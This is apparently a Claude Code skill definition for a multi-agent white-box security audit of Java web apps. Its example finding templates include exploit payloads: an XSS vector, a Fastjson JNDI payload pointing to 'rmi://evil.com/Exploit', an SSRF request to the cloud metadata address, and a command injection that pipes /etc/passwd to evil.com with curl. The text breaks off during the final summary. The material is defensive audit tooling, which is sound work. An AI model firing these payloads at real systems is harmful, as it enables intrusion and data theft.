---
name: audit-scan
description: Use when the user invokes /audit-scan, or says "run security audit", "scan for vulnerabilities", "find SQL injection", "check XSS", "audit dependencies", "security scan", "漏洞扫描", "安全审计", "渗透测试", "代码审计", "白盒审计", "组件漏洞", "SQL注入检查", "越权检查", "反序列化检查", "SSRF检查", "命令注入检查", "全面安全检查". Triggered after /audit-discover to perform 6-category parallel vulnerability scanning on discovered assets.
---

# /audit-scan — 安全审计

## Overview

基于知识图谱（graph.json）和资产清单（assets/），对项目进行 6 类安全漏洞并行审计。6 个子 Agent 各负责一类漏洞，主 Agent 负责上下文裁剪、结果聚合去重、覆盖率检查和补充审计。

## When to Use

**命令触发：**
- `/audit-scan` — 全量审计
- `/audit-scan --type sqli --type authz` — 指定类型
- `/audit-scan --risk-level CRITICAL` — 仅高危
- `/audit-scan --budget 300000` — 设定 Token 预算
- `/audit-scan --model opus` — 指定所有 Agent 使用相同模型

**自然语言触发（中英文）：**
- "安全审计" / "漏洞扫描" / "代码审计" / "白盒审计" / "渗透测试"
- "帮我扫描一下这个项目" / "找一下漏洞" / "全面安全检查"
- "检查 SQL 注入" / "越权检查" / "组件漏洞" / "反序列化风险" / "SSRF 检查"
- "scan for vulnerabilities" / "run security audit" / "pentest this codebase"
- "find security bugs" / "audit this project" / "code security review"
- "做一次安全评估" / "代码安全分析" / "检测安全问题"

**前置条件：** `.claude/audit/graph.json` 和 `.claude/audit/assets/routes.json` 必须存在。

**When NOT to use:**
- 图谱还不存在 → `/audit-init`
- 资产未提取 → `/audit-discover`
- 仅查看覆盖率 → `/audit-coverage`

## Execution Flow

```
/audit-scan [--type <types>] [--risk-level <level>] [--budget <N>] [--confidence <t>]
    │
    ▼
┌─ Phase 0: 信息收集 + AI 模型配置 ──────────┐
│  • 检查 graph.json + assets/ 是否存在      │
│  • 解析审计参数                           │
│  • 缺口 → AskUserQuestion                │
│  • AI 模型分配: 统一/混合/自定义           │
│  • 并发策略: 全并行/分批 (自动确定)        │
└────────────┬─────────────────────────────┘
             ▼
┌─ Phase 1: 风险分级 + 审计规划 ────────────┐
│  • 读 graph.json + assets/               │
│  • 每路由计算风险分数 → CRITICAL/HIGH/... │
│  • 按预算+模型分配裁剪审计范围            │
└────────────┬─────────────────────────────┘
             ▼
┌─ Phase 2: 上下文裁剪 ─────────────────────┐
│  • 按漏洞类型提取相关代码片段              │
│  • 每个 Agent ≤3 万字符                   │
└────────────┬─────────────────────────────┘
             ▼
┌─ Phase 3: 6 Agent 并行审计 ────────────────┐
│  Agent-SCA / SQL注入 / XSS / 反序列化      │
│  / SSRF-命令注入 / 越权                    │
└────────────┬─────────────────────────────┘
             ▼
┌─ Phase 4: 聚合 + 去重 + 覆盖率 ────────────┐
│  • (文件+行号+类型) 去重                   │
│  • 交叉验证增强置信度                      │
│  • 覆盖率矩阵检查 → 缺失补审               │
└────────────┬─────────────────────────────┘
             ▼
┌─ Phase 5: 输出 findings/ + coverage.json ──┐
│  终端输出统计摘要                          │
└──────────────────────────────────────────┘
```

## Phase 0: 信息收集

### 0.1 前置检查

检查必需文件存在：

```
Read .claude/audit/graph.json     → 不存在 → 提示 /audit-init
Read .claude/audit/assets/routes.json → 不存在 → 提示 /audit-discover
```

### 0.2 解析已知信息

从用户命令提取：
- `--type <sca|sqli|xss|deser|ssrf|authz>`：审计类型，默认 all
- `--risk-level <CRITICAL|HIGH|MEDIUM|LOW>`：最低风险级别，默认 HIGH
- `--budget <N>`：Token 预算上限，默认 200000
- `--confidence <0-1>`：置信度阈值，默认 0.7

### 0.3 缺口提问

| 缺口 | 问题 | 选项 |
|------|------|------|
| 未指定 --type | 审计类型？ | ① 全量6类 all (Recommended) ② SCA组件漏洞 ③ SQL注入 ④ XSS ⑤ 反序列化 ⑥ SSRF+命令注入 ⑦ 越权 **(多选)** |
| 未指定 --risk-level | 最低风险级别？ | ① HIGH (Recommended, 审计CRITICAL+HIGH) ② CRITICAL ③ MEDIUM ④ LOW (全量) |
| 未指定 --budget | Token 预算？ | ① 20万 Token (Recommended) ② 10万 (优先高危) ③ 30万 (深度审计) ④ 不限 |

### 0.4 AI 模型与并发策略

> **重要**：6 个子 Agent 并行执行时，需要为每个 Agent 指定 AI 模型。同一模型并行调用可能遇到 API 速率限制。

**提问模板**：

```
┌─────────────────────────────────────────┐
│ AI 模型配置                              │
│                                          │
│ 6 个审计 Agent 并行运行，每个可使用不同模型: │
│                                          │
│ ○ 统一模型 (Recommended)                 │
│   所有 Agent 使用相同模型                 │
│   ┌──────────────────────────────────┐  │
│   │ 选择模型:                         │  │
│   │ ○ Opus (深度分析, 慢, 最贵)       │  │
│   │ ○ Sonnet (Recommended, 均衡)      │  │
│   │ ○ Haiku (快速, 便宜, 适合大批量)   │  │
│   └──────────────────────────────────┘  │
│   ⚠️ 同一模型并发6个Agent，系统将自动:    │
│      • 分批执行 (每批2-3个) 避免限流     │
│      • 预计总耗时: Opus~8min Sonnet~4min │
│                                          │
│ ○ 按审计类型分配模型 (高级)               │
│   SCA:      [Haiku ▼] (模式匹配为主)      │
│   SQL注入:  [Opus  ▼] (需深度推理)       │
│   XSS:      [Sonnet▼]                    │
│   反序列化: [Opus  ▼] (需Gadget链分析)   │
│   SSRF:     [Sonnet▼]                    │
│   越权:     [Opus  ▼] (需权限逻辑推理)   │
│   → 6个Agent可全并行 (不同模型各自限流)   │
│                                          │
│ ○ 自定义: 手动为每个Agent指定模型         │
└─────────────────────────────────────────┘
```

**并发策略（自动处理）**：

| 场景 | 策略 | 说明 |
|------|------|------|
| 统一模型(6 Agent 同一模型) | 分批并发 | 每批 2-3 个并行, 批间等待 30s 避免 429 限流 |
| 混合模型(不同 Agent 不同模型) | 全量并行 | 不同模型的 API endpoint 各自独立限流, 6 个可同时启动 |
| 所有 Agent 用 Haiku | 全量并行 | Haiku 速率限制宽松, 可一次全部启动 |

> 用户无需手动处理并发。主 Agent 在调度时根据模型分配自动选择并发策略。

### 0.5 回显确认

```
✅ 审计配置确认:
   • 审计类型: 全量 (SCA + SQL注入 + XSS + 反序列化 + SSRF + 越权)
   • 风险级别: HIGH 及以上
   • Token 预算: 20万
   • 置信度阈值: 0.7
   • 审计范围: 156 条路由, 42 张表, 87 个依赖

   • AI 模型分配:
     SCA:      Haiku   (模式匹配)
     SQL注入:  Opus    (深度推理)
     XSS:      Sonnet  (均衡)
     反序列化: Opus    (Gadget链分析)
     SSRF:     Sonnet  (均衡)
     越权:     Opus    (权限逻辑推理)
   • 并发策略: 全量并行 (混合模型, 各自独立限流)

→ 确认执行?
```

## Phase 1: 风险分级 + 审计规划

### 1.1 读取输入

```
Read .claude/audit/graph.json
Read .claude/audit/assets/routes.json
Read .claude/audit/assets/permissions.json
Read .claude/audit/assets/db-mapping.json
```

### 1.2 风险分级规则

对每条路由计算风险分数，分为 CRITICAL / HIGH / MEDIUM / LOW：

| 风险因子 | 权重 | CRITICAL 条件 | HIGH 条件 |
|----------|:----:|---------------|-----------|
| 认证状态 | 3 | 无认证 + 有写操作 | 无认证 |
| DB 操作类型 | 3 | INSERT/UPDATE/DELETE + 无认证 | INSERT/UPDATE/DELETE |
| 敏感数据 | 2 | 表含 password/token/身份证 | 表含 phone/email/地址 |
| 参数类型 | 2 | @RequestBody(复杂对象) + 无验证 | @RequestParam(字符串拼接) |
| 反序列化入口 | 3 | readObject/ObjectInputStream 调用 | — |
| 外部请求 | 2 | URL 参数可控 + HttpURLConnection | RestTemplate/HttpClient 调用 |
| 权限复杂度 | 1 | 多角色交叉 + 水平越权可能 | — |
| 历史漏洞 | 2 | 同文件有已修复漏洞 | — |

**分级阈值：**

```
score ≥ 10 → CRITICAL
score ≥ 6  → HIGH
score ≥ 3  → MEDIUM
score < 3  → LOW
```

### 1.3 预算分配（模型感知）

```
默认 20 万 Token 分配 (混合模型: Opus×3 + Sonnet×2 + Haiku×1):

  Agent           模型     Token预算  审计项          并发批次
  ─────────────────────────────────────────────────────────
  Agent-SCA:      Haiku    max 1.0万  (全部依赖)      批次1
  Agent-SQL注入:  Opus     max 4.5万  (CRITICAL+HIGH) 批次1
  Agent-XSS:      Sonnet   max 3.5万  (CRITICAL+HIGH) 批次1
  Agent-反序列化: Opus     max 2.5万  (CRITICAL)      批次2
  Agent-SSRF:     Sonnet   max 2.0万  (HIGH)          批次2
  Agent-越权:     Opus     max 4.0万  (全部)          批次2
  聚合+补审:               max 2.5万
  ─────────────────────────────────────────
  总预算:                 20.0 万
```

> **模型感知规则**：
> - Opus 适合：SQL注入、反序列化、越权 (需深度代码推理和攻击链分析)
> - Sonnet 适合：XSS、SSRF (需上下文理解和输出转义判断)
> - Haiku 适合：SCA (CVE 版本匹配为主，无需复杂推理)
>
> **并发策略**（自动确定）：
> - 混合模型 → 全量 6 并行 (不同模型各自独立 API endpoint，互不限制)
> - 统一模型 → 分 2-3 批 (每批 2-3 个，批间间隔 30s)，避免 API 429 限流
>
> 若 `--budget 100000`，各 Agent 预算等比收缩，优先裁剪 MEDIUM/LOW 级别的审计项。

## Phase 2: 上下文裁剪

主 Agent 不参与审计，只做上下文裁剪。从 graph.json + assets/ 中为每个子 Agent 提取精准的代码片段。

### 裁剪模板

| Agent | 提取内容 | 来源 |
|-------|---------|------|
| SCA | Dependency 节点列表 (groupId:artifactId:version) + pom.xml/build.gradle 片段 | graph.json + 源码 |
| SQL注入 | CRITICAL+HIGH 路由的 DAO 方法 SQL 代码片段 + 参数组装代码 | graph.json + code_trimmer |
| XSS | CRITICAL+HIGH 路由的 response 输出代码片段 (JSP/Thymeleaf/JSON) | graph.json + code_trimmer |
| 反序列化 | EXTENDS 边节点 + readObject 调用代码 | graph.json cypher + code_trimmer |
| SSRF | 外部 URL 参数 + HttpURLConnection/RestTemplate 调用代码 | graph.json + code_trimmer |
| 越权 | permissions.json 矩阵 + db-mapping.json 调用链 + Controller 方法代码 | assets/ + code_trimmer |

```bash
# 按行号提取代码片段 (每个 Agent 独立执行)
python scripts/code_trimmer.py \
  --graph .claude/audit/graph.json \
  --assets .claude/audit/assets/ \
  --agent <sca|sqli|xss|deser|ssrf|authz> \
  --risk-level CRITICAL,HIGH \
  --repo <project_path> \
  --max-chars 30000
```

## Phase 3: 6 Agent 并行审计

### 3.0 调度策略

根据 Phase 0 确定的模型分配和并发策略启动 Agent：

**混合模型 → 全量并行：**
```
parallel([
  () => agent(prompt_sca,     { model: "haiku",  label: "SCA审计" }),
  () => agent(prompt_sqli,    { model: "opus",   label: "SQL注入审计" }),
  () => agent(prompt_xss,     { model: "sonnet", label: "XSS审计" }),
  () => agent(prompt_deser,   { model: "opus",   label: "反序列化审计" }),
  () => agent(prompt_ssrf,    { model: "sonnet", label: "SSRF审计" }),
  () => agent(prompt_authz,   { model: "opus",   label: "越权审计" }),
])
// 6 个 Agent 同时启动，不同模型各自独立限流
```

**统一模型 → 分批并发：**
```
批次1 (并行):  Agent-SCA + Agent-SQL注入 + Agent-XSS
等待 30s...
批次2 (并行):  Agent-反序列化 + Agent-SSRF + Agent-越权
// 同模型分批避免 429 Too Many Requests
```

> 每个 Agent 调用时传入 `model` 参数。若不传，Agent 继承主会话模型。

所有 Agent 只审计自己负责的漏洞类型，严格按给定模板输出。

### 共用输出规范：`affectedRoutes` — 受影响接口清单

> **每个 finding 必须包含完整的受影响接口列表**，方便后续 `/audit-diff` 和人工复测时精确定位。

每个 finding 中的 `affectedRoutes` 数组格式：

```json
{
  "affectedRoutes": [
    {
      "fullPath": "/myapp/api/user/list",
      "method": "GET",
      "handler": "UserController.list()",
      "module": "user",
      "params": [
        { "name": "sortColumn", "in": "query", "type": "String", "sampleValue": "id" },
        { "name": "page", "in": "query", "type": "Integer", "sampleValue": "1" }
      ],
      "auth": "ShiroAuth",
      "retestCommand": "curl -X GET 'http://host/myapp/api/user/list?sortColumn=id&page=1' -H 'Authorization: Bearer <token>'"
    }
  ]
}
```

**`affectedRoutes` 字段说明**：

| 字段 | 说明 | 用途 |
|------|------|------|
| `fullPath` | 完整路径（含 basePath） | 构造复测 URL |
| `method` | HTTP 方法 | 构造复测请求 |
| `handler` | Controller 方法 | 定位代码 |
| `module` | 所属模块 | 按模块筛选 |
| `params` | 请求参数（含 sampleValue） | 构造复测 Payload |
| `auth` | 认证方式 | 复测时配置鉴权 |
| `retestCommand` | 可直接执行的 curl 命令 | 一键复测 |

**区分规则**：

- **直接受影响**：漏洞代码在该路由的调用链上 → `affectedRoutes` 中 `impact: "direct"`
- **间接受影响**：共用同一段漏洞代码但不同入口 → `affectedRoutes` 中 `impact: "indirect"`
- **命令模板变量**：`retestCommand` 中使用 `<token>` / `<host>` 占位符，用户替换后直接执行

---

### Agent-SCA: 组件漏洞审计

```
Agent 名称: audit-scan-sca

输入:
  • Dependency 节点列表 (groupId:artifactId:version)
  • pom.xml / build.gradle / package.json 片段

审计逻辑:
  1. 对每个依赖，匹配 CVE 数据库 (通过已知漏洞特征):
     • 版本范围判断 (如 spring-web < 5.3.32 存在 CVE-2024-XXXX)
     • 间接依赖追溯 (A→B→C，C 有漏洞则 A 受影响)
  2. 可达性分析:
     • 项目代码是否调用了受影响的方法/类
     • 调用路径: API → Controller → Service → 受影响组件
  3. 评估 CVSS 并去重 (同一 CVE 影响多模块只记一次)

输出: .claude/audit/findings/sca.json

格式:
{
  "findings": [
    {
      "id": "SCA-001",
      "dependency": { "groupId": "org.springframework", "artifactId": "spring-web", "version": "5.3.30" },
      "cve": "CVE-2024-22262",
      "cvss": 8.1,
      "severity": "HIGH",
      "description": "Spring Framework URL parsing with host validation bypass",
      "reachable": true,
      "callPath": ["GET /myapp/api/redirect", "RedirectController.redirect()", "UriComponentsBuilder.fromUriString()"],
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/redirect",
          "method": "GET",
          "handler": "RedirectController.redirect()",
          "module": "common",
          "impact": "direct",
          "params": [
            { "name": "url", "in": "query", "type": "String", "sampleValue": "https://example.com" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X GET 'http://<host>/myapp/api/redirect?url=https://example.com' -H 'Authorization: Bearer <token>'"
        }
      ],
      "fixedVersion": "5.3.32",
      "recommendation": "升级 spring-web 至 5.3.32+"
    }
  ],
  "summary": {
    "totalDeps": 87,
    "vulnerableDeps": 5,
    "totalCVEs": 12,
    "reachableCVEs": 8,
    "bySeverity": { "CRITICAL": 3, "HIGH": 5, "MEDIUM": 4 }
  }
}
```

> ⚠️ Agent-SCA 使用内置知识进行 CVE 匹配，不依赖外部 CVE 数据库。对不确定的匹配，标注 `confidence: "low"` 并要求人工确认。

---

### Agent-SQL注入: SQL 注入审计

```
Agent 名称: audit-scan-sqli

输入:
  • CRITICAL+HIGH 路由的完整调用链代码片段
  • DAO 方法中的 SQL 语句 (MyBatis XML / JPA @Query / 字符串拼接)
  • 参数定义 (来自 routes.json 的 params)

审计逻辑:
  1. 识别 SQL 注入模式:
     a. 字符串拼接: "SELECT * FROM " + tableName + " WHERE id=" + id
     b. 动态 ORDER BY/GROUP BY: 参数直接拼入 ORDER BY ${column}
     c. MyBatis ${} 占位符 (非预编译)
     d. Like 模糊查询: LIKE '%${keyword}%'
     e. IN 子句手动拼接: IN (" + ids + ")
  2. 追溯参数来源:
     • @RequestParam → 可被 URL QueryString 控制
     • @PathVariable → 可被 URL Path 控制
     • @RequestBody → 可被 JSON Body 控制
     • Header → 可被 HTTP Header 控制
  3. 验证防护措施:
     • 是否有输入校验 (@Valid/@NotNull/@Pattern)
     • 是否使用参数化查询 (#{} vs ${})
     • 是否有 WAF/Filter 统一防护

输出: .claude/audit/findings/sqli.json

格式:
{
  "findings": [
    {
      "id": "SQLI-001",
      "severity": "CRITICAL",
      "route": "GET /myapp/api/user/list",
      "filePath": "com/xxx/dao/UserDAO.java",
      "lineNumber": 45,
      "injectionType": "ORDER BY 注入",
      "vulnerableCode": "SELECT * FROM user ORDER BY ${sortColumn} ${sortOrder}",
      "controllableParam": { "name": "sortColumn", "in": "query", "type": "String" },
      "exploitation": "?sortColumn=(CASE WHEN ...) 盲注",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/user/list",
          "method": "GET",
          "handler": "UserController.list()",
          "module": "user",
          "impact": "direct",
          "params": [
            { "name": "sortColumn", "in": "query", "type": "String", "sampleValue": "id" },
            { "name": "sortOrder", "in": "query", "type": "String", "sampleValue": "ASC" },
            { "name": "page", "in": "query", "type": "Integer", "sampleValue": "1" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X GET 'http://<host>/myapp/api/user/list?sortColumn=id&sortOrder=ASC&page=1' -H 'Authorization: Bearer <token>'"
        },
        {
          "fullPath": "/myapp/api/user/export",
          "method": "GET",
          "handler": "UserController.export()",
          "module": "user",
          "impact": "indirect",
          "params": [
            { "name": "sortColumn", "in": "query", "type": "String", "sampleValue": "createTime" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X GET 'http://<host>/myapp/api/user/export?sortColumn=createTime' -H 'Authorization: Bearer <token>'"
        }
      ],
      "fix": "将 sortColumn 改为白名单校验: if (!Set.of('id','name','createTime').contains(sortColumn)) throw ..."
    }
  ],
  "summary": {
    "totalReviewed": 45,
    "findings": { "CRITICAL": 3, "HIGH": 5, "MEDIUM": 2 },
    "falsePositives": 0
  }
}
```

---

### Agent-XSS: 跨站脚本审计

```
Agent 名称: audit-scan-xss

输入:
  • CRITICAL+HIGH 路由的响应输出代码片段
  • 模板文件 (JSP/Thymeleaf/FreeMarker) 或 JSON 序列化代码
  • 用户输入参数 (来自 routes.json)

审计逻辑:
  1. 识别输出上下文:
     a. HTML 标签体: <div>${userInput}</div> → 需 HTML 编码
     b. HTML 属性: <input value="${userInput}"> → 需属性编码
     c. JavaScript: <script>var x = '${userInput}';</script> → 需 JS 编码
     d. JSON 响应: {"name": "${userInput}"} → JSON 序列化是否安全
     e. CSS: <style>.cls { background: url(${userInput}); }</style>
  2. 检查转义机制:
     • JSP: 是否使用 <c:out> 或 fn:escapeXml
     • Thymeleaf: th:text (安全) vs th:utext (不安全)
     • 后端: 是否有全局 XSS Filter
     • JSON: Jackson @JsonRawValue 误用
  3. CSP 头检查: 是否设置 Content-Security-Policy

输出: .claude/audit/findings/xss.json

格式:
{
  "findings": [
    {
      "id": "XSS-001",
      "severity": "HIGH",
      "route": "GET /myapp/api/device/search",
      "filePath": "src/resources/templates/device.html",
      "lineNumber": 23,
      "outputContext": "HTML标签体",
      "vulnerableCode": "<div>${deviceName}</div>",
      "controllableParam": { "name": "keyword", "in": "query" },
      "exploitation": "?keyword=<img src=x onerror=alert(1)>",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/device/search",
          "method": "GET",
          "handler": "DeviceController.search()",
          "module": "device",
          "impact": "direct",
          "params": [
            { "name": "keyword", "in": "query", "type": "String", "sampleValue": "<img src=x onerror=alert(1)>" },
            { "name": "page", "in": "query", "type": "Integer", "sampleValue": "1" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X GET 'http://<host>/myapp/api/device/search?keyword=test&page=1' -H 'Authorization: Bearer <token>'"
        }
      ],
      "fix": "改用 <div th:text=\"${deviceName}\"> 或添加 HTML 编码 Filter"
    }
  ],
  "summary": {
    "totalReviewed": 128,
    "findings": { "CRITICAL": 0, "HIGH": 4, "MEDIUM": 7 },
    "cspHeaderDetected": false
  }
}
```

---

### Agent-反序列化: 反序列化漏洞审计

```
Agent 名称: audit-scan-deser

输入:
  • EXTENDS 边节点列表 (实现了 Serializable 的类)
  • readObject / ObjectInputStream 调用代码
  • Fastjson / Jackson / XStream 反序列化入口

审计逻辑:
  1. Java 原生反序列化:
     • ObjectInputStream.readObject() 调用点
     • 输入来源: HTTP Request Body / Cookie / 文件上传
     • Class 白名单/黑名单机制是否存在
  2. JSON 反序列化 (Fastjson/Jackson):
     • Fastjson: JSON.parseObject(input) 是否启用 autoType
     • Jackson: enableDefaultTyping() 调用
     • @type 字段是否可被攻击者控制
  3. 利用链检查:
     • ClassPath 中是否有已知 Gadget (CommonsCollections/Spring/...)
     • 能否通过 EXTENDS 边追溯可达的 Gadget 类

输出: .claude/audit/findings/deser.json

格式:
{
  "findings": [
    {
      "id": "DESER-001",
      "severity": "CRITICAL",
      "route": "POST /myapp/api/device/import",
      "filePath": "com/xxx/controller/DeviceController.java",
      "lineNumber": 88,
      "entryType": "Fastjson",
      "vulnerableCode": "DeviceDTO dto = JSON.parseObject(body, DeviceDTO.class, Feature.SupportAutoType)",
      "controllableParam": { "name": "body", "in": "body" },
      "gadgetAvailable": true,
      "gadgetName": "com.sun.rowset.JdbcRowSetImpl",
      "exploitation": "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"rmi://evil.com/Exploit\"}",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/device/import",
          "method": "POST",
          "handler": "DeviceController.importData()",
          "module": "device",
          "impact": "direct",
          "params": [
            { "name": "body", "in": "body", "type": "JSON", "sampleValue": "{\"deviceName\":\"test\"}" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X POST 'http://<host>/myapp/api/device/import' -H 'Content-Type: application/json' -H 'Authorization: Bearer <token>' -d '{\"@type\":\"java.lang.String\",\"value\":\"test\"}'"
        }
      ],
      "fix": "关闭 autoType: JSON.parseObject(body, DeviceDTO.class) 或升级 Fastjson 至安全版本"
    }
  ],
  "summary": {
    "totalEntries": 15,
    "findings": { "CRITICAL": 2, "HIGH": 1, "MEDIUM": 0 },
    "serializableClasses": 89,
    "dangerousDeserLibs": ["Fastjson 1.2.68"]
  }
}
```

---

### Agent-SSRF: SSRF + 命令注入审计

```
Agent 名称: audit-scan-ssrf

输入:
  • HIGH 级别路由中涉及外部 URL/HTTP 调用的代码片段
  • Runtime.exec() / ProcessBuilder 调用代码
  • URL 参数可控性分析

审计逻辑:
  1. SSRF:
     a. URL 参数来源: @RequestParam / @RequestBody
     b. HTTP 客户端: HttpURLConnection / RestTemplate / HttpClient / OkHttp
     c. URL 校验: 是否有白名单/黑名单/协议限制
     d. DNS Rebinding 防护: 是否校验解析后 IP
  2. 命令注入:
     a. Runtime.exec() / ProcessBuilder 调用
     b. 参数是否来自用户输入
     c. 是否使用 shell (cmd.exe / /bin/sh -c)

输出: .claude/audit/findings/ssrf.json

格式:
{
  "findings": [
    {
      "id": "SSRF-001",
      "severity": "HIGH",
      "route": "POST /myapp/api/device/export-pdf",
      "filePath": "com/xxx/service/ExportService.java",
      "lineNumber": 56,
      "type": "SSRF",
      "vulnerableCode": "URL url = new URL(templateUrl); HttpURLConnection conn = url.openConnection();",
      "controllableParam": { "name": "templateUrl", "in": "body", "type": "String" },
      "exploitation": "{\"templateUrl\":\"http://169.254.169.254/metadata/\"}",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/device/export-pdf",
          "method": "POST",
          "handler": "ExportService.exportPdf()",
          "module": "device",
          "impact": "direct",
          "params": [
            { "name": "templateUrl", "in": "body", "type": "String", "sampleValue": "https://templates.example.com/default.html" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X POST 'http://<host>/myapp/api/device/export-pdf' -H 'Content-Type: application/json' -H 'Authorization: Bearer <token>' -d '{\"templateUrl\":\"http://169.254.169.254/metadata/\"}'"
        }
      ],
      "fix": "URL 白名单校验 + 禁用内网 IP: if (!allowedHosts.contains(url.getHost())) throw ..."
    },
    {
      "id": "CMDI-001",
      "severity": "CRITICAL",
      "route": "GET /myapp/api/report/export",
      "type": "命令注入",
      "vulnerableCode": "Runtime.getRuntime().exec(\"wkhtmltopdf \" + filename)",
      "controllableParam": { "name": "filename", "in": "query" },
      "exploitation": "?filename=test; curl evil.com/$(cat /etc/passwd)",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/report/export",
          "method": "GET",
          "handler": "ReportController.export()",
          "module": "report",
          "impact": "direct",
          "params": [
            { "name": "filename", "in": "query", "type": "String", "sampleValue": "monthly_report" }
          ],
          "auth": "None",
          "retestCommand": "curl -X GET 'http://<host>/myapp/api/report/export?filename=test;id'"
        }
      ],
      "fix": "使用 ProcessBuilder + 参数数组: new ProcessBuilder(\"wkhtmltopdf\", filename)"
    }
  ],
  "summary": {
    "totalReviewed": 32,
    "findings": { "CRITICAL": 1, "HIGH": 3, "MEDIUM": 2 },
    "byType": { "SSRF": 4, "commandInjection": 2 }
  }
}
```

---

### Agent-越权: 权限绕过审计

```
Agent 名称: audit-scan-authz

输入:
  • permissions.json (权限矩阵)
  • db-mapping.json (API→DB 调用链)
  • routes.json (接口清单，含 basePath + fullPath)
  • Controller 方法代码片段

审计逻辑:
  1. 垂直越权 (Vertical):
     a. 低权限角色能否访问高权限接口
     b. 接口缺少权限注解但有敏感操作
     c. 权限注解配置错误 (如 @RequiresPermissions("user:read" 写了 "user:readd")
  2. 水平越权 (Horizontal / IDOR):
     a. 资源 ID 参数 (userId, orderId, deviceId) 是否校验归属
     b. GET /api/user/{id} → 用户 A 能否查看用户 B 的数据
     c. Controller 方法中是否有 owner 校验: if (!userId.equals(currentUser)) ...
  3. 未授权访问:
     a. permissions.json 中标注的 unprotectedRoutes
     b. 是否包含敏感操作 (数据导出/删除/修改)

输出: .claude/audit/findings/authz.json

格式:
{
  "findings": [
    {
      "id": "AUTHZ-001",
      "severity": "HIGH",
      "route": "GET /myapp/api/user/{id}",
      "type": "IDOR (水平越权)",
      "filePath": "com/xxx/controller/UserController.java",
      "lineNumber": 34,
      "vulnerableCode": "User user = userDAO.selectById(id); return user;",
      "controllableParam": { "name": "id", "in": "path" },
      "missingCheck": "未校验 id 是否属于当前登录用户",
      "exploitation": "修改 URL 中 {id} 可查看任意用户信息",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/api/user/{id}",
          "method": "GET",
          "handler": "UserController.getById()",
          "module": "user",
          "impact": "direct",
          "params": [
            { "name": "id", "in": "path", "type": "Long", "sampleValue": "1001" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "# 用用户A的token访问用户B的数据\ncurl -X GET 'http://<host>/myapp/api/user/1002' -H 'Authorization: Bearer <token_of_user_A>'"
        },
        {
          "fullPath": "/myapp/api/user/{id}/orders",
          "method": "GET",
          "handler": "OrderController.getUserOrders()",
          "module": "order",
          "impact": "indirect",
          "params": [
            { "name": "id", "in": "path", "type": "Long", "sampleValue": "1001" }
          ],
          "auth": "ShiroAuth",
          "retestCommand": "curl -X GET 'http://<host>/myapp/api/user/1002/orders' -H 'Authorization: Bearer <token_of_user_A>'"
        }
      ],
      "fix": "添加归属校验: if (!id.equals(SecurityUtils.getCurrentUserId())) throw new UnauthorizedException()"
    },
    {
      "id": "AUTHZ-002",
      "severity": "CRITICAL",
      "route": "POST /myapp/admin/config/update",
      "type": "垂直越权",
      "requiredPermission": "admin:config:write",
      "actualCheck": "无权限注解",
      "exploitation": "普通用户可直接 POST 修改系统配置",
      "affectedRoutes": [
        {
          "fullPath": "/myapp/admin/config/update",
          "method": "POST",
          "handler": "AdminConfigController.update()",
          "module": "admin",
          "impact": "direct",
          "params": [
            { "name": "configKey", "in": "body", "type": "String", "sampleValue": "system.maxUploadSize" },
            { "name": "configValue", "in": "body", "type": "String", "sampleValue": "104857600" }
          ],
          "auth": "None (缺失权限注解)",
          "retestCommand": "curl -X POST 'http://<host>/myapp/admin/config/update' -H 'Content-Type: application/json' -H 'Authorization: Bearer <token_of_normal_user>' -d '{\"configKey\":\"test\",\"configValue\":\"test\"}'"
        }
      ],
      "fix": "添加 @RequiresPermissions(\"admin:config:write\") 注解"
    }
  ],
  "summary": {
    "totalReviewed": 156,
    "findings": { "CRITICAL": 3, "HIGH": 8, "MEDIUM": 4 },
    "byType": { "IDOR": 7, "vertical": 5, "unauthenticated": 3 },
    "unprotectedSensitiveRoutes": ["POST /myapp/admin/config/update", "GET /myapp/api/user/export"]
  }
}
```

---

## Phase 4: 聚合 + 去重 + 覆盖率

### 4.1 收集结果

等待 6 个 Agent 完成，收集产出。某个 Agent 失败不影响其他。

### 4.2 去重

按 `(filePath, lineNumber, type)` 三重去重：
- 同一代码点被多个 Agent 报告 → 保留最高严重度版本
- 同一漏洞影响多条路由 → 在 `affectedRoutes` 中列出所有受影响的

### 4.3 交叉验证

对置信度低的发现用主 Agent 复核：
- 取 2 个不同角度的 prompt 让 Agent 独立判断是否为真实漏洞
- 至少 1 个确认才保留

### 4.4 覆盖率检查 + 补审

```json
覆盖率矩阵计算:
  对每条路由 × 每种漏洞类型:
    "GET /myapp/api/user/{id}|sqli"  → "done" (已审计)
    "GET /myapp/api/user/{id}|xss"   → "done" (已审计)
    "GET /myapp/api/user/{id}|deser" → "n/a"  (无反序列化入口)
    "POST /myapp/api/device/import|sqli" → "pending" (遗漏!)

→ 发现 pending 项 → 补充审计 (最多 2 轮补审循环)
```

补审循环限制：
- 最多 2 轮
- 每轮补审项不超过 10 条
- 超出部分标记 `"skipped"` 并说明"受预算限制"

### 4.5 写入 coverage.json

```json
{
  "matrix": {
    "GET /myapp/api/user/list|sca": "done",
    "GET /myapp/api/user/list|sqli": "done",
    "GET /myapp/api/user/list|xss": "done",
    "GET /myapp/api/user/list|deser": "n/a",
    "GET /myapp/api/user/list|ssrf": "n/a",
    "GET /myapp/api/user/list|authz": "done",
    "POST /myapp/api/device/import|sqli": "pending",
    ...
  },
  "findings_count": {
    "sca": 12,
    "sqli": 8,
    "xss": 5,
    "deser": 3,
    "ssrf": 2,
    "authz": 15
  },
  "last_scan": "2026-05-31T15:30:00Z",
  "skipped": {
    "POST /myapp/api/device/import|sqli": "budget_exhausted",
    ...
  }
}
```

## Phase 5: 终端输出

```
✅ 安全审计完成

────────────────────────────────────────────
  📊 总体统计
────────────────────────────────────────────
  审计接口:     150 / 156 (96.2%)
  发现漏洞:     45
  ├─ 🔴 CRITICAL:  9
